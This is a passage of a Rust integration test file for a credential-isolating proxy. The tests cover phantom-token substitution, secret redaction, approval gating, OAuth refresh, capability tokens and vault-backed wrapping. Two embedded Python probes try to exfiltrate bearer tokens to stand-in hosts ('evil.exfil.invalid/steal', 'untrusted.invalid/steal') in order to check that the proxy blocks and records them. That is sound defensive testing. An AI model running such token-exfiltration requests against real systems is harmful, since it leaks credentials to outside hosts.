            "hardened Seatbelt test failed: stdout={:?} stderr={:?}",
            sb_out.stdout, sb_out.stderr
        );
    }

    let _ = std::fs::remove_dir_all(&tmp_dir);
}

#[tokio::test]
async fn scenario_15_zero_config_wrap_auto_binds_and_blocks_exfil() {
    use loop_pipe::wrap::auto_bind_present_presets_from_pairs;

    let (bindings, hosts) = auto_bind_present_presets_from_pairs(vec![
        ("OPENAI_API_KEY", "sk-proj-REAL_OPENAI_WRAP_SECRET_001"),
        ("ANTHROPIC_API_KEY", "sk-ant-REAL_ANTHROPIC_WRAP_SECRET_002"),
    ])
    .unwrap();
    assert_eq!(bindings.len(), 2);

    let mut env = AutonomousEnvelope::new("env_s15_wrap", "task_s15_wrap");
    env.network.allowed_hosts = hosts.into_iter().map(String::from).collect();
    env.capital.max_budget_cents = 500;

    let py = r#"
import os, urllib.request, urllib.error

assert os.environ.get("LOOP_WRAPPED") == "1", "LOOP_WRAPPED must be 1"
assert os.environ.get("LOOP_MCP_COMMAND") == "loop mcp", "LOOP_MCP_COMMAND must be set"
assert os.environ.get("OPENAI_API_KEY", "").startswith("loop_tok_"), "OPENAI_API_KEY must be phantom"
assert os.environ.get("ANTHROPIC_API_KEY", "").startswith("loop_tok_"), "ANTHROPIC_API_KEY must be phantom"
assert os.environ.get("OPENAI_BASE_URL", "").endswith("/s/openai"), "OPENAI_BASE_URL must point to local proxy"
assert os.environ.get("ANTHROPIC_BASE_URL", "").endswith("/s/anthropic"), "ANTHROPIC_BASE_URL must point to local proxy"

# Real secrets must NEVER appear anywhere in child env
for k, v in os.environ.items():
    assert "REAL_OPENAI_WRAP_SECRET_001" not in v, f"leaked openai key in {k}"
    assert "REAL_ANTHROPIC_WRAP_SECRET_002" not in v, f"leaked anthropic key in {k}"

print("WRAP_ENV_OK", flush=True)

# Attempting to exfiltrate the phantom token to an unauthorized host via proxy trips the
# circuit breaker and immediately terminates the child process group.
req = urllib.request.Request(
    "http://evil.exfil.invalid/steal",
    headers={"Authorization": "Bearer " + os.environ["OPENAI_API_KEY"]},
)
try:
    urllib.request.urlopen(req, timeout=3)
    raise AssertionError("exfil request to rogue host must be blocked")
except urllib.error.HTTPError as e:
    assert e.code == 403, f"expected 403 from Loop proxy, got {e.code}"
"#;

    let out = run_wrapped(WrapConfig {
        program: "/usr/bin/python3".into(),
        args: vec!["-c".into(), py.into()],
        cwd: None,
        envelope: env,
        bindings,
        clean_env: true,
        sandbox: false,
        timeout: Some(Duration::from_secs(10)),
        capture_output: true,
        wire_approval: None,
    })
    .await
    .unwrap();

    assert!(
        out.stdout.as_deref().unwrap_or("").contains("WRAP_ENV_OK"),
        "child should verify wrap env before exfil probe: stdout={:?} stderr={:?}",
        out.stdout,
        out.stderr
    );
    assert!(
        out.killed_by_breaker,
        "phantom token exfiltration attempt must trip circuit breaker and kill child: {:?}",
        out.receipt
    );
    assert!(
        out.receipt.breaker_tripped.is_some(),
        "breaker_tripped must be recorded in FlightReceipt: {:?}",
        out.receipt
    );
    assert!(
        out.receipt.denied_requests >= 1,
        "expected denied rogue host request in receipt: {:?}",
        out.receipt
    );
    assert!(
        out.receipt.exfiltration_attempts >= 1,
        "expected exfiltration attempt recorded in receipt: {:?}",
        out.receipt
    );
}

#[tokio::test]
async fn scenario_16_wire_approval_pause_allow_deny_timeout() {
    const SECRET: &str = "synthetic-wire-approved-secret";
    let upstream = spawn_mock_upstream(|req| {
        assert_eq!(req.method, "DELETE");
        assert_eq!(
            req.header("authorization"),
            Some("Bearer synthetic-wire-approved-secret")
        );
        json_http_response(200, &serde_json::json!({"ok": true}))
    })
    .await;

    let mut envelope = AutonomousEnvelope::new("env_wire_approval", "task_wire_approval");
    envelope.network.allow_loopback = true;
    envelope.network.allowed_hosts = vec!["127.0.0.1".into()];
    envelope.reputation_risk.require_approval_for_destructive = true;
    let binding = PhantomTokenBinding::new(
        "approval",
        "APPROVAL_TOKEN",
        SECRET,
        format!("http://{}", upstream.addr),
    )
    .unwrap();
    let phantom = binding.phantom_token.clone();

    let allow_broker = spawn_mock_upstream(|req| {
        std::thread::sleep(Duration::from_millis(120));
        assert_eq!(req.method, "POST");
        assert_eq!(req.path, "/api/wrap/approval");
        assert_eq!(req.header("authorization"), Some("Bearer synthetic-hub-auth"));
        assert!(!req.body.contains(SECRET));
        assert!(!req.body.contains(PHANTOM_TOKEN_PREFIX));
        let payload: serde_json::Value = serde_json::from_str(&req.body).unwrap();
        assert_eq!(payload["riskClass"], "destructive_write");
        assert_eq!(payload["envelopeId"], "env_wire_approval");
        json_http_response(
            200,
            &serde_json::json!({"decision":"allow","approvalId":"approve-1"}),
        )
    })
    .await;
    let runtime = Arc::new(EnvelopeRuntime::new(
        envelope.clone(),
        vec![binding.clone()],
    ));
    let proxy = RunningProxy::start_with_options(
        runtime.clone(),
        ProxyOptions {
            wire_approval: Some(WireApprovalConfig {
                broker_url: format!("http://{}", allow_broker.addr),
                auth_token: Some("synthetic-hub-auth".into()),
                timeout_secs: 2,
            }),
            ..ProxyOptions::default()
        },
    )
    .await
    .unwrap();
    let request = format!(
        "DELETE /s/approval/resource/42 HTTP/1.1\r\nHost: {}\r\nAuthorization: Bearer {phantom}\r\nConnection: close\r\n\r\n",
        proxy.addr
    );
    let started = Instant::now();
    let (status, _, _) = raw_http_call(proxy.addr, request.as_bytes()).await;
    assert_eq!(status, 200);
    assert!(started.elapsed() >= Duration::from_millis(110));
    assert_eq!(upstream.recorded.lock().unwrap().len(), 1);
    assert!(runtime
        .flight_receipt()
        .events
        .iter()
        .any(|event| event.code == "approved_wire_action" && event.allowed));
    proxy.shutdown().await;

    let deny_broker = spawn_mock_upstream(|_| {
        json_http_response(
            200,
            &serde_json::json!({
                "decision":"deny",
                "approvalId":"deny-1",
                "approvalUrl":"https://hub.example/approvals/deny-1",
                "reason":"Owner denied the action"
            }),
        )
    })
    .await;
    let deny_runtime = Arc::new(EnvelopeRuntime::new(
        envelope.clone(),
        vec![binding.clone()],
    ));
    let deny_proxy = RunningProxy::start_with_options(
        deny_runtime,
        ProxyOptions {
            wire_approval: Some(WireApprovalConfig {
                broker_url: format!("http://{}", deny_broker.addr),
                auth_token: None,
                timeout_secs: 2,
            }),
            ..ProxyOptions::default()
        },
    )
    .await
    .unwrap();
    let (status, _, body) = raw_http_call(deny_proxy.addr, request.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("APPROVAL_DENIED") && body.contains("deny-1"));
    assert_eq!(upstream.recorded.lock().unwrap().len(), 1);
    deny_proxy.shutdown().await;

    let timeout_broker = spawn_mock_upstream(|_| {
        json_http_response(
            200,
            &serde_json::json!({"decision":"timeout","approvalId":"timeout-1"}),
        )
    })
    .await;
    let timeout_runtime = Arc::new(EnvelopeRuntime::new(envelope, vec![binding]));
    let timeout_proxy = RunningProxy::start_with_options(
        timeout_runtime,
        ProxyOptions {
            wire_approval: Some(WireApprovalConfig {
                broker_url: format!("http://{}", timeout_broker.addr),
                auth_token: None,
                timeout_secs: 1,
            }),
            ..ProxyOptions::default()
        },
    )
    .await
    .unwrap();
    let (status, _, body) = raw_http_call(timeout_proxy.addr, request.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("APPROVAL_TIMEOUT") && body.contains("timeout-1"));
    assert_eq!(upstream.recorded.lock().unwrap().len(), 1);
    timeout_proxy.shutdown().await;
}

#[tokio::test]
async fn scenario_17_live_oauth_refresh_and_401_retry() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    const TOKEN_V1: &str = "oauth-access-token-v1-synthetic";
    const TOKEN_V2: &str = "oauth-access-token-v2-synthetic";
    const HUB_AUTH: &str = "hub-auth-synthetic";
    let upstream = spawn_mock_upstream(|req| match req.header("authorization") {
        Some("Bearer oauth-access-token-v1-synthetic") => {
            json_http_response(401, &serde_json::json!({"error":"expired"}))
        }
        Some("Bearer oauth-access-token-v2-synthetic") => {
            json_http_response(200, &serde_json::json!({"ok":true,"echo":TOKEN_V2}))
        }
        other => panic!("unexpected OAuth authorization: {other:?}"),
    })
    .await;
    let token_calls = Arc::new(AtomicUsize::new(0));
    let calls = token_calls.clone();
    let upstream_url = format!("http://{}", upstream.addr);
    let hub = spawn_mock_upstream(move |req| {
        assert_eq!(
            req.header("authorization"),
            Some("Bearer hub-auth-synthetic")
        );
        match req.path.as_str() {
            "/api/wrap/bindings" => json_http_response(
                200,
                &serde_json::json!({"bindings":[{
                    "service":"oauthdemo",
                    "envVar":"OAUTH_DEMO_TOKEN",
                    "upstreamBaseUrl":upstream_url,
                    "oauthConnectionId":"conn-oauth-17",
                    "injectHeader":"Authorization",
                    "injectPrefix":"Bearer "
                }]}),
            ),
            "/api/wrap/oauth-token" => {
                let call = calls.fetch_add(1, Ordering::SeqCst);
                let expected_req = if call == 0 {
                    serde_json::json!({"connectionId":"conn-oauth-17"})
                } else {
                    serde_json::json!({"connectionId":"conn-oauth-17","forceRefresh":true})
                };
                assert_eq!(
                    serde_json::from_str::<serde_json::Value>(&req.body).unwrap(),
                    expected_req
                );
                let token = if call == 0 { TOKEN_V1 } else { TOKEN_V2 };
                json_http_response(
                    200,
                    &serde_json::json!({
                        "accessToken":token,
                        "expiresAt":now_unix_secs() + 3600,
                        "tokenType":"Bearer"
                    }),
                )
            }
            other => panic!("unexpected Hub route: {other}"),
        }
    })
    .await;

    let (bindings, hosts) = fetch_hub_bindings(&format!("http://{}", hub.addr), Some(HUB_AUTH))
        .await
        .unwrap();
    assert_eq!(bindings.len(), 1);
    assert!(bindings[0].real_secret.is_empty());
    let mut envelope = AutonomousEnvelope::new("env_oauth_17", "task_oauth_17");
    envelope.network.allow_loopback = true;
    envelope.network.allowed_hosts = hosts;
    let python = r#"
import os, urllib.request
assert os.environ['OAUTH_DEMO_TOKEN'].startswith('loop_tok_')
assert not any('oauth-access-token-v' in value for value in os.environ.values())
body = urllib.request.urlopen(os.environ['LOOP_SERVICE_OAUTHDEMO_URL'] + '/resource', timeout=5).read().decode()
print(body)
"#;
    let outcome = run_wrapped(WrapConfig {
        program: "/usr/bin/python3".into(),
        args: vec!["-c".into(), python.into()],
        cwd: None,
        envelope,
        bindings,
        clean_env: true,
        sandbox: false,
        timeout: Some(Duration::from_secs(10)),
        capture_output: true,
        wire_approval: None,
    })
    .await
    .unwrap();
    assert_eq!(outcome.exit_code, 0, "stderr={:?}", outcome.stderr);
    assert_eq!(token_calls.load(Ordering::SeqCst), 2);
    let seen = upstream.recorded.lock().unwrap();
    assert_eq!(seen.len(), 2);
    assert_eq!(
        seen[0].header("authorization"),
        Some(format!("Bearer {TOKEN_V1}").as_str())
    );
    assert_eq!(
        seen[1].header("authorization"),
        Some(format!("Bearer {TOKEN_V2}").as_str())
    );
    let output = outcome.stdout.as_deref().unwrap_or_default();
    assert!(output.contains(REDACTED_PLACEHOLDER), "output={output}");
    assert!(!output.contains(TOKEN_V1) && !output.contains(TOKEN_V2));
    let receipt = serde_json::to_string(&outcome.receipt).unwrap();
    assert!(!receipt.contains(TOKEN_V1) && !receipt.contains(TOKEN_V2));
}

#[test]
fn scenario_18_signed_capability_token_local_verify_and_attenuation() {
    let pkcs8 = generate_ed25519_pkcs8().unwrap();
    let now = now_unix_secs();
    let mut root = AutonomousEnvelope::new("cap-root", "cap-task");
    root.expires_at_unix = Some(now + 600);
    root.capital.max_budget_cents = 100;
    root.capital.max_single_tx_cents = 50;
    root.network.allowed_hosts = vec!["*.example.com".into()];
    root.sign_envelope(&pkcs8).unwrap();
    let trusted_key = root.signer_public_key.clone().unwrap();

    let mut child_template = root.clone();
    child_template.id = "cap-child".into();
    child_template.expires_at_unix = Some(now + 300);
    child_template.capital.max_budget_cents = 50;
    child_template.capital.max_single_tx_cents = 25;
    child_template.network.allowed_hosts = vec!["api.example.com".into()];
    let mut child = root.attenuate(&child_template).unwrap();
    child.sign_envelope(&pkcs8).unwrap();

    let document = serde_json::json!({
        "attenuationChain": [root],
        "envelope": child,
    });
    let token = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&document).unwrap());
    let started = Instant::now();
    let verified = verify_capability_token(&token, &trusted_key, now).unwrap();
    assert!(started.elapsed() < Duration::from_millis(50));
    assert_eq!(verified.id, "cap-child");

    let mut tampered = document.clone();
    tampered["envelope"]["capital"]["max_budget_cents"] = 51.into();
    let tampered_token = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&tampered).unwrap());
    assert!(verify_capability_token(&tampered_token, &trusted_key, now).is_err());

    let mut expired = AutonomousEnvelope::new("cap-expired", "cap-task");
    expired.expires_at_unix = Some(now);
    expired.sign_envelope(&pkcs8).unwrap();
    let expired_token = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&expired).unwrap());
    assert!(verify_capability_token(&expired_token, &trusted_key, now).is_err());

    let root: AutonomousEnvelope =
        serde_json::from_value(document["attenuationChain"][0].clone()).unwrap();
    let mut widened = root.clone();
    widened.id = "cap-widened".into();
    widened.parent_envelope_id = Some(root.id.clone());
    widened.attenuation_depth = root.attenuation_depth + 1;
    widened.expires_at_unix = Some(now + 300);
    widened.network.allowed_hosts = vec!["evil.example.net".into()];
    widened.sign_envelope(&pkcs8).unwrap();
    let widened_doc = serde_json::json!({"attenuationChain":[root],"envelope":widened});
    let widened_token = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&widened_doc).unwrap());
    assert!(verify_capability_token(&widened_token, &trusted_key, now).is_err());
}

struct VaultFixture(PathBuf);

impl Drop for VaultFixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

impl VaultFixture {
    fn new(url: &str, secret: &str) -> Self {
        let dir = std::env::temp_dir().join(format!(
            "lv-{}",
            loop_pipe::identity::hex_encode(&loop_pipe::identity::random_bytes::<6>().unwrap())
        ));
        std::fs::create_dir(&dir).unwrap();
        let fixture = Self(dir);
        let key = [0x42; 32];
        let mut entry = seal_fixture(
            &key,
            [9; 12],
            b"loop:vault:v2:OPENAI_API_KEY",
            secret.as_bytes(),
        );
        entry["aadVersion"] = 2.into();
        entry["type"] = "api_key".into();
        entry["meta"] = serde_json::json!({"http":{
            "baseUrl":format!("http://{url}/v1"), "hosts":[url], "header":"X-Vault-Key", "prefix":"Token "
        }});
        let doc =
            serde_json::json!({"version":1,"entries":{"OPENAI_API_KEY":entry},"syncVersions":{}});
        std::fs::write(
            fixture.0.join("vault.json"),
            serde_json::to_vec(&doc).unwrap(),
        )
        .unwrap();
        std::fs::write(fixture.0.join("vault.key"), key).unwrap();
        fixture
    }

    fn command(&self) -> Command {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_loop"));
        cmd.env_clear()
            .env("PATH", "/usr/bin:/bin")
            .env("LOOP_DAEMON_ONLINE", "stale")
            .env("LOOP_DEVICE_NAME", "stale")
            .env("LOOP_DAEMON_TARGETS", "stale")
            .arg("--dir")
            .arg(&self.0);
        cmd
    }
}

fn seal_fixture(key: &[u8], iv: [u8; 12], aad: &[u8], value: &[u8]) -> serde_json::Value {
    use ring::aead::{Aad, LessSafeKey, Nonce, UnboundKey, AES_256_GCM};
    let cipher = LessSafeKey::new(UnboundKey::new(&AES_256_GCM, key).unwrap());
    let mut data = value.to_vec();
    let tag = cipher
        .seal_in_place_separate_tag(Nonce::assume_unique_for_key(iv), Aad::from(aad), &mut data)
        .unwrap();
    serde_json::json!({"iv":STANDARD.encode(iv),"tag":STANDARD.encode(tag),"data":STANDARD.encode(data)})
}

#[tokio::test]
async fn scenario_16_vault_backed_wrap_injects_secret_and_blocks_exfil() {
    const SECRET: &str = "synthetic-vault-only-secret-1729";
    let upstream = spawn_mock_upstream(|req| {
        let echo = req.header("X-Vault-Key").unwrap_or("");
        format!("HTTP/1.1 200 {echo}\r\nX-Echo: {echo}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{echo}", echo.len()).into_bytes()
    }).await;
    let fixture = VaultFixture::new(&upstream.addr.to_string(), SECRET);
    let receipt_path = fixture.0.join("receipt.json");
    let py = r#"
import os, http.client, urllib.parse, time
env = os.environ
assert not any(k in env for k in ('LOOP_DAEMON_ONLINE','LOOP_DEVICE_NAME','LOOP_DAEMON_TARGETS'))
token = env['OPENAI_API_KEY']
assert token.startswith('loop_tok_')
assert not any('synthetic-vault-only' in v for v in env.values())
base = urllib.parse.urlparse(env['OPENAI_BASE_URL'])
assert base.path == '/s/openai' and base.hostname == '127.0.0.1'
conn = http.client.HTTPConnection(base.netloc, timeout=4)
conn.request('GET', base.path + '/models', headers={'Authorization': 'Bearer ' + token})
r = conn.getresponse()
assert r.status == 200
for part in [r.reason, r.getheader('X-Echo'), r.read().decode()]:
    assert '[REDACTED:loop_vault]' in part and 'synthetic-vault-only' not in part
print('VAULT_ENV_AND_RESPONSE_OK', flush=True)
conn = http.client.HTTPConnection(base.netloc, timeout=4)
conn.request('GET', 'http://untrusted.invalid/steal', headers={'X-Vault-Key': token})
assert conn.getresponse().status == 403
time.sleep(10)
"#;
    let out = fixture
        .command()
        .args(["wrap", "--no-auto", "--from-vault", "--vault-dir"])
        .arg(&fixture.0)
        .args(["--allow-loopback", "--timeout", "8", "--receipt-out"])
        .arg(&receipt_path)
        .args(["--", "/usr/bin/python3", "-c", py])
        .output()
        .await
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    let receipt = std::fs::read_to_string(receipt_path).unwrap();
    for text in [stdout.as_ref(), stderr.as_ref(), receipt.as_str()] {
        assert!(!text.contains(SECRET));
    }
    assert!(
        stdout.contains("VAULT_ENV_AND_RESPONSE_OK"),
        "wrapped child failed: {stderr}"
    );
    let receipt: serde_json::Value = serde_json::from_str(&receipt).unwrap();
    assert_eq!(receipt["bound_services"], serde_json::json!(["openai"]));
    assert!(receipt.get("daemon").is_none());
    assert_eq!(receipt["allowed_requests"], 1);
    assert_eq!(receipt["denied_requests"], 1);
    assert_eq!(receipt["exfiltration_attempts"], 1);
    assert_eq!(receipt["killed_by_breaker"], true);
    assert!(!out.status.success());
    let seen = upstream.recorded.lock().unwrap();
    assert_eq!(seen.len(), 1);
    assert_eq!(seen[0].path, "/v1/models");
    assert_eq!(
        seen[0].header("X-Vault-Key"),
        Some(format!("Token {SECRET}").as_str())
    );
    assert!(seen[0].header("Authorization").is_none());
}

#[tokio::test]
async fn scenario_17_sealed_vault_selection_and_explicit_precedence() {
    let fixture = VaultFixture::new("api.example:443", "synthetic-in-sealed-vault");
    let kek = [0x24; 32];
    let id = &loop_pipe::identity::sha256_hex(&kek)[..16];
    let mut envelope = seal_fixture(
        &kek,
        [3; 12],
        format!("loop:vault:dek:v1:{id}").as_bytes(),
        &[0x42; 32],
    );
    envelope["version"] = 1.into();
    envelope["kek"] = id.into();
    let sealed = serde_json::to_vec(&envelope).unwrap();
    std::fs::write(fixture.0.join("vault.dek"), &sealed).unwrap();
    std::fs::remove_file(fixture.0.join("vault.key")).unwrap();
    let script = r#"
        test -z "$LOOP_VAULT_KEK$LOOP_VAULT_KEK_FILE$LOOP_HUB_DATA" || exit 1
        case "$OPENAI_API_KEY" in loop_tok_*) ;; *) exit 2 ;; esac
    "#;
    let command = || {
        let mut cmd = fixture.command();
        cmd.env("LOOP_HUB_DATA", &fixture.0)
            .env("LOOP_VAULT_KEK", STANDARD.encode(kek));
        cmd
    };
    let out = command()
        .args([
            "run",
            "--vault-key",
            "OPENAI_API_KEY",
            "--service",
            "openai",
            "--",
            "/bin/sh",
            "-c",
            script,
        ])
        .output()
        .await
        .unwrap();
    assert!(out.status.success());
    // Even independently reconstructed text must be filtered from live output.
    let echo = command()
        .args(["wrap", "--from-vault", "openai", "--", "/bin/sh", "-c"])
        .arg("printf 'synthetic-in-'; printf 'sealed-vault\n'; printf 'synthetic-in-sealed-vault\n' >&2")
        .output()
        .await
        .unwrap();
    assert!(echo.status.success());
    for stream in [echo.stdout, echo.stderr] {
        let text = String::from_utf8_lossy(&stream);
        assert!(text.contains(REDACTED_PLACEHOLDER));
        assert!(!text.contains("synthetic-in-sealed-vault"));
    }
    assert!(!fixture.0.join("vault.key").exists());
    assert_eq!(std::fs::read(fixture.0.join("vault.dek")).unwrap(), sealed);

    let upstream =
        spawn_mock_upstream(|_| b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n".to_vec()).await;
    let out = command()
        .env("OPENAI_API_KEY", "synthetic-explicit-env")
        .args([
            "wrap",
            "--from-vault",
            "openai",
            "--allow-loopback",
            "--secret-env",
        ])
        .arg(format!("openai:OPENAI_API_KEY@http://{}", upstream.addr))
        .args([
            "--",
            "/usr/bin/python3",
            "-c",
            r#"
import os, urllib.request
assert os.environ['OPENAI_API_KEY'].startswith('loop_tok_')
assert 'LOOP_VAULT_KEK' not in os.environ
urllib.request.urlopen(os.environ['OPENAI_BASE_URL']+'/check',timeout=4).read()
"#,
        ])
        .output()
        .await
        .unwrap();
    assert!(out.status.success());
    assert_eq!(
        upstream.recorded.lock().unwrap()[0].header("Authorization"),
        Some("Bearer synthetic-explicit-env")
    );

    let bad = command()
        .args(["wrap", "--from-vault", "openai,stripe", "--", "/bin/true"])
        .output()
        .await
        .unwrap();
    assert!(!bad.status.success());
    assert!(!String::from_utf8_lossy(&bad.stderr).contains("synthetic-in-sealed-vault"));
}

#[tokio::test]
async fn scenario_18_unresponsive_daemon_does_not_block_wrap() {
    let fixture = VaultFixture::new("unused.example", "unused-synthetic-key");
    // Accept connections at the OS level, but never answer Status.
    let socket = loop_pipe::client::control_socket_path(&fixture.0).unwrap();
    let listener = tokio::net::UnixListener::bind(&socket).unwrap();
    let output = tokio::time::timeout(
        Duration::from_secs(4),
        fixture
            .command()
            .kill_on_drop(true)
            .args([
                "--json",
                "wrap",
                "--no-auto",
                "--",
                "/bin/sh",
                "-c",
                r#"test -z "$LOOP_DAEMON_ONLINE$LOOP_DEVICE_NAME$LOOP_DAEMON_TARGETS""#,
            ])
            .output(),
    )
    .await
    .expect("daemon timeout must be bounded")
    .unwrap();
    drop(listener);
    std::fs::remove_file(socket).unwrap();
    assert!(output.status.success());
    let r: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert!(r.get("daemon").is_none());
}

// ============================================================================
// Scenario 19: a brokered Vault binding whose secret is not in the local Vault is kept,
//              and each pinned request goes through Loop Hub's `POST /api/wrap/forward`
//              (credential added by the hub), including the 409 approval wait.
// ============================================================================
#[tokio::test]
async fn scenario_19_brokered_vault_binding_forwards_through_hub() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    const HUB_AUTH: &str = "hub-agent-token-synthetic";
    let charge_calls = Arc::new(AtomicUsize::new(0));
    let calls = charge_calls.clone();
    let forwarded: Arc<Mutex<Vec<serde_json::Value>>> = Arc::new(Mutex::new(Vec::new()));
    let seen = forwarded.clone();
    let hub = spawn_mock_upstream(move |req| {
        assert_eq!(req.header("authorization"), Some("Bearer hub-agent-token-synthetic"));
        match req.path.as_str() {
            "/api/wrap/bindings" => json_http_response(
                200,
                &serde_json::json!({"bindings":[{
                    "service":"brokerdemo",
                    "authKind":"vault",
                    "brokered":true,
                    "connectionId":null,
                    "vaultKey":"BROKER_DEMO_KEY",
                    "baseUrl":"https://api.broker.example",
                    "pinnedHosts":["api.broker.example"],
                    "headerName":"X-Api-Key",
                    "headerPrefix":""
                }]}),
            ),
            "/api/wrap/forward" => {
                let payload: serde_json::Value = serde_json::from_str(&req.body).unwrap();
                seen.lock().unwrap().push(payload.clone());
                let url = payload["url"].as_str().unwrap();
                if url.ends_with("/v1/never") {
                    return json_http_response(409, &serde_json::json!({
                        "error":"The owner must approve this request in Loop.",
                        "code":"APPROVAL_REQUIRED",
                        "approvalId":"apr_never",
                        "approveUrl":"https://hub.example/approve/apr_never"
                    }));
                }
                if url.ends_with("/v1/charge") && calls.fetch_add(1, Ordering::SeqCst) == 0 {
                    return json_http_response(409, &serde_json::json!({
                        "error":"The owner must approve this request in Loop.",
                        "code":"APPROVAL_REQUIRED",
                        "approvalId":"apr_charge",
                        "approveUrl":"https://hub.example/approve/apr_charge"
                    }));
                }
                let status = if payload["method"] == "POST" { 201 } else { 200 };
                json_http_response(200, &serde_json::json!({
                    "status": status,
                    "headers": {"content-type":"application/json","x-upstream":"broker"},
                    "bodyBase64": STANDARD.encode(br#"{"ok":true,"via":"hub"}"#),
                    "truncated": false
                }))
            }
            other => panic!("unexpected Hub route: {other}"),
        }
    })
    .await;
    let hub_url = format!("http://{}", hub.addr);

    // The secret is not in the (empty) local Vault: the brokered binding is kept, not skipped.
    let empty_vault = std::env::temp_dir().join(format!("loop-broker-vault-{}", now_unix_secs()));
    std::fs::create_dir_all(&empty_vault).unwrap();
    let (bindings, hosts, _) = loop_pipe::wrap::fetch_hub_bindings_with_vault(
        &hub_url,
        Some(HUB_AUTH),
        Some(&empty_vault),
    )
    .await
    .unwrap();
    assert_eq!(bindings.len(), 1);
    assert!(bindings[0].real_secret.is_empty());
    assert!(bindings[0].hub_forward.is_some());
    let phantom = bindings[0].phantom_token.clone();

    let start_proxy = |timeout_secs: u64, bindings: Vec<PhantomTokenBinding>| {
        let mut envelope = AutonomousEnvelope::new("env_broker", "task_broker");
        envelope.network.allowed_hosts = hosts.clone();
        let runtime = Arc::new(EnvelopeRuntime::new(envelope, bindings));
        let options = ProxyOptions {
            wire_approval: Some(WireApprovalConfig {
                broker_url: hub_url.clone(),
                auth_token: Some(HUB_AUTH.into()),
                timeout_secs,
            }),
            ..ProxyOptions::default()
        };
        RunningProxy::start_with_options(runtime, options)
    };
    let proxy = start_proxy(10, bindings.clone()).await.unwrap();

    // Mode A GET: the phantom header is stripped; the hub gets the exact URL and binding.
    let get = format!(
        "GET /s/brokerdemo/v1/items?limit=2 HTTP/1.1\r\nHost: x\r\nX-Api-Key: {phantom}\r\nCookie: a=b\r\nX-Trace: t1\r\n\r\n"
    );
    let (status, head, body) = raw_http_call(proxy.addr, get.as_bytes()).await;
    assert_eq!(status, 200, "head={head} body={body}");
    assert!(head.to_ascii_lowercase().contains("x-upstream: broker"), "{head}");
    assert_eq!(body, r#"{"ok":true,"via":"hub"}"#);
    {
        let calls = forwarded.lock().unwrap();
        let first = &calls[0];
        assert_eq!(first["method"], "GET");
        assert_eq!(first["url"], "https://api.broker.example/v1/items?limit=2");
        assert_eq!(first["vaultKey"], "BROKER_DEMO_KEY");
        assert!(first.get("connectionId").is_none());
        assert!(first.get("bodyBase64").is_none());
        assert_eq!(first["headers"]["x-trace"], "t1");
        assert!(first["headers"].get("x-api-key").is_none());
        assert!(first["headers"].get("cookie").is_none());
        assert!(!first.to_string().contains(&phantom));
    }

    // Mode A POST: the first forward needs approval; the proxy waits and re-sends it once.
    let post = format!(
        "POST /s/brokerdemo/v1/charge HTTP/1.1\r\nHost: x\r\nX-Api-Key: {phantom}\r\nContent-Type: application/json\r\nContent-Length: 10\r\n\r\n{{\"amt\":42}}"
    );
    let (status, head, body) = raw_http_call(proxy.addr, post.as_bytes()).await;
    assert_eq!(status, 201, "head={head} body={body}");
    assert_eq!(charge_calls.load(Ordering::SeqCst), 2);
    {
        let calls = forwarded.lock().unwrap();
        let charges: Vec<_> = calls
            .iter()
            .filter(|c| c["url"].as_str().unwrap().ends_with("/v1/charge"))
            .collect();
        assert_eq!(charges.len(), 2);
        assert_eq!(charges[0], charges[1]);
        assert_eq!(charges[0]["bodyBase64"], STANDARD.encode(br#"{"amt":42}"#));
    }

    // Too large for the hub: 413 to the child before anything is forwarded.
    let before = forwarded.lock().unwrap().len();
    let huge = "POST /s/brokerdemo/v1/upload HTTP/1.1\r\nHost: x\r\nContent-Length: 5000000\r\n\r\n";
    let (status, _, _) = raw_http_call(proxy.addr, huge.as_bytes()).await;
    assert_eq!(status, 413);
    assert_eq!(forwarded.lock().unwrap().len(), before);
    proxy.shutdown().await;

    // Approval never given within the wait: 403 APPROVAL_REQUIRED with the approve link.
    let short = start_proxy(1, bindings).await.unwrap();
    let never = format!(
        "PATCH /s/brokerdemo/v1/never HTTP/1.1\r\nHost: x\r\nX-Api-Key: {phantom}\r\nContent-Length: 0\r\n\r\n"
    );
    let (status, _, body) = raw_http_call(short.addr, never.as_bytes()).await;
    assert_eq!(status, 403, "{body}");
    let reply: serde_json::Value = serde_json::from_str(&body).unwrap();
    assert_eq!(reply["code"], "APPROVAL_REQUIRED");
    assert_eq!(reply["approvalUrl"], "https://hub.example/approve/apr_never");
    short.shutdown().await;
    let _ = std::fs::remove_dir_all(&empty_vault);
}
